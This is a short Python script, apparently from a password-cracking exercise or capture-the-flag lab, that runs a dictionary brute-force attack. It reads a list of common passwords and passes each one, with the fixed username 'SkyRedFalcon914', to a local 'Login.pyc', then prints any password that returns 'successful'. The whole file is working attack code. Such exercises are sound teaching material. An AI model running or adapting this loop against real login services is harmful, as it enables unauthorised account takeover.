import subprocess

password_open = open("MostCommonPWs")
password_read = password_open.read()
password_list = password_read.splitlines()

for password in password_list:
    login_try = subprocess.run(["python3", "Login.pyc", "SkyRedFalcon914", password], capture_output=True)
    #print(login_try)

    if b"successful" in login_try.stdout:
        print(password)

#print(password_list)
## login account name: SkyRedFalcon914



